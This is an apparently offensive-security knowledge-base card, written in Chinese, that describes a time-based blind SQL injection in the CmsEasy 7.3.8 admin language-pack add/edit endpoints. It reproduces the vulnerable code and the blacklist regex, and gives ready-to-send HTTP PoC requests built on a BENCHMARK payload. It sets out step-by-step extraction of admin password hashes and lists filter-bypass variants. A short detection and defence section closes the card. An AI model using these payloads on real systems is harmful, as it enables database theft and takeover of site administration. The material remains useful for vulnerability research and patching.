---
id: web-generic-sqli-cmseasy-language-admin-id-benchmark-blacklist-bypass
title: CmsEasy 后台语言包 add/edit_action：id 直接拼接 getrows，inject_check 黑名单不拦 and/if/benchmark 可时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: cmseasy-language-admin-id-concat-benchmark-blind-sqli
tags:
- php
- cmseasy
- cms
- sqli
- blind-sqli
- blacklist-bypass
- benchmark
- admin
cve: []
severity: high
confidence: high
affected_versions: CmsEasy 7.3.8
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1215
  verified_at: '2026-12-14T04:57:25+08:00'
  notes: 已对照原文全文与 19 张图核对：图11/13 add/edit_action 的 id 直接拼入 getrows；图12 inject_check 黑名单正则与卡一致；图14/16 benchmark 载荷响应约 4374ms/4111ms。affected_versions=CmsEasy 7.3.8 由原文明确。dedup 首候选为卡自身，其余入口不同。未执行 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-cmseasy-language-admin-id-benchmark-blacklist-bypass/
draft: false
kb_aliases:
- CmsEasy SQL 注入
- language_admin id 注入
- inject_check 黑名单绕过
- benchmark 时间盲注
- CmsEasy 7.3.8 SQLi
- getrows id 拼接
---

## 一句话结论

CmsEasy 7.3.8 的 `lib/admin/language_admin.php` 在 `add_action` 与 `edit_action` 中把 GET 参数 `id` 直接拼进 `$lang->getrows('id='.$langid, 1)`，框架的注入检测 `inject_check()` 只是黑名单正则（拦 `select|insert|update|'|"|*|../|./|union|into|load_file|outfile`），不拦 `and`/`if`/`benchmark`；因此用 `id=1 and if(1,BENCHMARK(5000000,md5(1)),1)#` 这种不含被拦关键字的载荷即可做时间盲注，按响应延时逐位提取数据。

## 原理

- **注入点**：`add_action()` 中 `$langid=front::get('id');` 后直接 `$langdata = $lang->getrows('id='.$langid, 1);`；`edit_action()` 是同样的拼接。`front::get()` 返回 `$_GET` 参数，`id` 未做类型转换或参数化，直接进入 SQL 的 `WHERE id=` 位置。
- **黑名单检测函数**：作者从被加密混淆的核心代码中恢复出的 `inject_check($sql_str)` 为
  `return preg_match('@select|insert|update|\'|"|\*|\*|\.\.\/|\.\/|union|into|load_file|outfile@is', $sql_str);`
  即只拦 `select/insert/update`、单双引号、星号、`../`、`./`、`union`、`into`、`load_file`、`outfile`。原文文字称还过滤了 `sleep` 等，但恢复出的正则未见 `sleep`；无论哪种情况，`benchmark()` 都不在名单内。
- **为什么时间盲注可行**：时间盲注不需要 `select`/`union` 等被拦关键字，只要能在布尔/条件表达式中触发延时即可。`id=1 and if(1,BENCHMARK(5000000,md5(1)),1)#` 中 `and`、`if`、`benchmark`、`md5` 均未被黑名单命中；`#` 注释掉后续 SQL，保持语法完整。`BENCHMARK(5000000,md5(1))` 让 MySQL 重复计算 500 万次 md5，产生数秒延时，作为条件真假的可观测信号。
- **实测证据**：`add` 接口携带该载荷返回 200 且耗时约 4374 ms（正常响应 6285 字节页面）；`edit` 接口同样载荷耗时约 4111 ms，证明延时由注入条件触发而非网络抖动。
- **影响**：可在后台 `add`/`edit` 语言包接口上按布尔/时间条件提取数据库内容（管理员账号哈希、配置等）；结合同产品其他后台漏洞可进一步登录后台或 RCE。

## 触发条件

- 拥有可访问 `case=language&act=add` / `case=language&act=edit` 的后台会话（两个接口都在管理端）。
- 目标版本存在 `getrows('id='.$langid, 1)` 拼接（原文环境 CmsEasy 7.3.8）。
- 数据库为 MySQL/MariaDB 且 `BENCHMARK` 可用（默认可用）；若被禁用可换 `SLEEP()`（需先确认其是否在黑名单/被拦截）。
- 黑名单之外的条件关键字可用：`and`/`or`/`if`/`case when` 等。

## 利用步骤

1. 登录后台，抓取语言包管理请求：`POST /index.php?case=language&act=add&admin_dir=admin&site=default&id=1`（body 含 `submit=1`）或 `act=edit`（body 可带任意无关参数，如 `a=1`）。
2. 在 `id` 后追加时间条件载荷并注释后续：`id=1 and if(<条件>,BENCHMARK(5000000,md5(1)),1)#`。
3. 用响应耗时判断条件真假：延时数秒为真，正常返回为假；据此逐位提取数据（如 `ascii(substr((<子查询>),N,1))>M`，注意子查询需避开被拦关键字，必要时用等价函数/编码变形）。
4. 也可先做布尔盲注：`id=1 and <条件>#` 观察页面/记录是否存在差异。
5. 拿到管理员哈希后可离线破解，或结合其他后台功能继续利用。

## PoC

```http
# add_action：id 参数时间盲注（响应约 4.3 秒）
POST /index.php?case=language&act=add&admin_dir=admin&site=default&id=1%20and%20if(1,BENCHMARK(5000000,md5(1)),1)%23 HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>; login_username=admin; login_password=<登录校验值>
Content-Type: application/x-www-form-urlencoded
Content-Length: 8

submit=1
```

```http
# edit_action：同一拼接模式，响应约 4.1 秒
POST /index.php?case=language&act=edit&admin_dir=admin&site=default&id=1%20and%20if(1,BENCHMARK(5000000,md5(1)),1)%23 HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>; login_username=admin; login_password=<登录校验值>
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

a=1
```

注入点与过滤函数（原文恢复）：

```php
// add_action / edit_action
$langid = front::get('id');
$lang = new lang();
$langdata = $lang->getrows('id='.$langid, 1);

// 加密核心代码中的注入检测
function inject_check($sql_str) {
    return preg_match('@select|insert|update|\'|"|\*|\*|\.\.\/|\.\/|union|into|load_file|outfile@is', $sql_str);
}
```

## 变体与关联

- **同产品其他 SQLi 入口**：[[web-generic-sqli-cmseasy-crossall-execsql-encrypted-sqli-admin-credential]]（前台 `crossall` execsql 加密 SQLi 取管理员凭据）、[[web-generic-sqli-cmseasy-dorestore-upload-sql-file-execution]]（dorestore 上传 SQL 文件执行）；本卡是后台语言包 `id` 拼接 + `benchmark` 时间盲注，入口与过滤面不同。
- **黑名单绕过变体**：`BENCHMARK` 被拦时换 `SLEEP`、`GET_LOCK`、重子查询笛卡尔积延时；`and` 被拦时用 `&&`、`||`、`xor`；引号被拦时用十六进制/`char()` 构造字符串；`#` 被过滤时用 `-- ` 或 `/* */` 注释。
- **同类通用手法**：[[web-generic-sqli-keyword-blacklist-stripslashes-split-backslash-bypass]]（关键字黑名单的其他绕过思路）；任何「直接拼接 + 关键字黑名单」的 PHP 后台都可套用时间盲注验证流程。
- **边界**：需要后台权限；`id` 若被 `intval`/参数化则失效；`BENCHMARK` 大量计算会消耗数据库 CPU，测试时控制次数避免影响业务；`#` 在 URL 中需编码为 `%23`。

## 检测与防御

- **代码层**：`id` 强制 `intval` 或改用参数化查询/ORM 绑定；放弃关键字黑名单，改用类型校验与白名单；`inject_check` 这类正则无法覆盖注释符、函数名变形、编码等绕过面。
- **检测**：后台请求 `id` 参数出现 `and`、`if(`、`BENCHMARK`、`SLEEP`、`#`、`%23`、`--` 等特征；`case=language&act=add/edit` 请求响应时间异常（数秒级）且重复出现；数据库慢查询日志中出现 `BENCHMARK`/`SLEEP`。
- **防御**：后台强口令/MFA；WAF 拦截 SQL 关键字与注释符组合；数据库账号最小权限（无 `FILE` 权限，降低 `load_file/outfile` 风险）；关闭不必要的 `BENCHMARK` 使用场景并监控慢查询。
